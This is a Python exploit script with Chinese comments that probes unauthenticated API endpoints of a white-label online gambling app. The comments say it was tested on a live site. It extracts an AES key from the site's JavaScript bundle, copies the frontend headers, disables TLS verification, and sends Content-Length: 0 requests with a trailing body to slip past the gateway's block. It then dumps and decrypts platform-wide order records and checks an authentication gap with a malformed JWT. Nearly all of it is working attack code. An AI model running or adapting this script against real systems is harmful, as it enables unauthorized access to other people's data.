#!/usr/bin/env python3
# 白标博彩 /game-api-mic 只读接口未授权探测（实测靶: 某白标博彩 SPA，2026-11-03）
# 依赖: pip install cryptography
import base64, json, socket, ssl

HOST = "<target-domain>"
PORT = 443
# 32 字节 AES-256-GCM 密钥：从目标 app.<hash>.js 字符串表解出（换站必须重抓重解）
KEY = b"<AES_KEY_FROM_BUNDLE>"
# 业务头取值照抄前端 bundle 默认值；本例 source/business_code=30001002, business=1
HDRS = (
    "version: 1\r\n"
    "source: 30001002\r\n"
    "business: 1\r\n"
    "business_code: 30001002\r\n"
    "timezone: 8\r\n"
    "language: zh-CN\r\n"
    "content_language: zh-CN\r\n"
    "device_id: q1627probe0000000000000000000001\r\n"
    "Connection: close\r\n"
)

TARGETS = [
    "/game-api-mic/api/v1/gameOrder/getPlatformGameOrderList",   # 全平台流水
    "/game-api-mic/api/v1/gameCategory/getGameCategoryList",     # 游戏目录
    "/game-api-mic/api/v1/gameOrder/getUserGameOrderList",       # 本人订单（对照）
    "/game-api-mic/api/v1/gameOrder/getEsUserGameOrderList",     # ES 订单（对照）
    "/game-api-mic/api/v1/game/gameLogin",                       # 预期 401，鉴权中间件对照
]

def enc(obj):
    from cryptography.hazmat.primitives.ciphers.aead import AESGCM
    iv = b"\x00" * 12
    ct = AESGCM(KEY).encrypt(iv, json.dumps(obj, separators=(",", ":")).encode(), None)
    return base64.urlsafe_b64encode(iv + ct).decode().rstrip("=")

def dec(s):
    from cryptography.hazmat.primitives.ciphers.aead import AESGCM
    raw = base64.urlsafe_b64decode(s + "=" * (-len(s) % 4))
    return AESGCM(KEY).decrypt(raw[:12], raw[12:], None).decode("utf8", "replace")

def raw(req):
    s = socket.create_connection((HOST, PORT), timeout=15)
    ctx = ssl.create_default_context()
    ctx.check_hostname = False
    ctx.verify_mode = ssl.CERT_NONE
    ss = ctx.wrap_socket(s, server_hostname=HOST)
    data = b""
    try:
        ss.sendall(req)
        ss.settimeout(12)
        while len(data) < 200000:
            b = ss.recv(65536)
            if not b:
                break
            data += b
    except Exception:
        pass
    ss.close()
    return data.decode("utf8", "replace")

def dechunk(body):
    """响应是 Transfer-Encoding: chunked（CF 前置），必须先解块"""
    lines = body.split("\r\n")
    out, i = [], 0
    while i < len(lines):
        try:
            n = int(lines[i], 16)
        except ValueError:
            break
        if n == 0:
            break
        out.append(lines[i + 1])
        i += 2
    return "".join(out) if out else body

def call_cl0(path, plain, extra_headers=""):
    """关键技巧：Content-Length: 0 + 尾部挂 JSON 体，穿越网关 Request forbid"""
    inner = json.dumps(plain, separators=(",", ":")).encode()
    req = ("POST %s HTTP/1.1\r\nHost: %s\r\n%s%sContent-Type: application/json\r\n"
           "Content-Length: 0\r\n\r\n" % (path, HOST, HDRS, extra_headers)).encode() + inner
    return raw(req)

def call_normal(path, plain, extra_headers=""):
    inner = json.dumps(plain, separators=(",", ":")).encode()
    req = ("POST %s HTTP/1.1\r\nHost: %s\r\n%s%sContent-Type: application/json\r\n"
           "Content-Length: %d\r\n\r\n" % (path, HOST, HDRS, extra_headers, len(inner))).encode() + inner
    return raw(req)

def show(path, r):
    status = r.split("\r\n", 1)[0]
    body = dechunk(r.partition("\r\n\r\n")[2].strip())
    if '"aes_data"' in body:
        try:
            m = json.loads(body)["data"]["aes_data"]
            print(path, status, "AES-OK:", dec(m)[:400])
            return
        except Exception as e:
            print(path, status, "AES-FAIL:", e, body[:150])
            return
    print(path, status, body[:300])

if __name__ == "__main__":
    for p in TARGETS:
        show(p, call_cl0(p, {"aes_data": enc({"page": 1, "pageSize": 10})}))
    # 鉴权断层二次确认：带畸形 JWT → 402 而非 401
    p = "/game-api-mic/api/v1/gameOrder/getPlatformGameOrderList"
    show(p + "  [bad jwt]", call_cl0(
        p, {"aes_data": enc({"page": 1, "pageSize": 10})},
        extra_headers="authorization_jwt: eyJhbGciOiJIUzI1NiJ9.eyJ1aWQiOjF9.x\r\n"))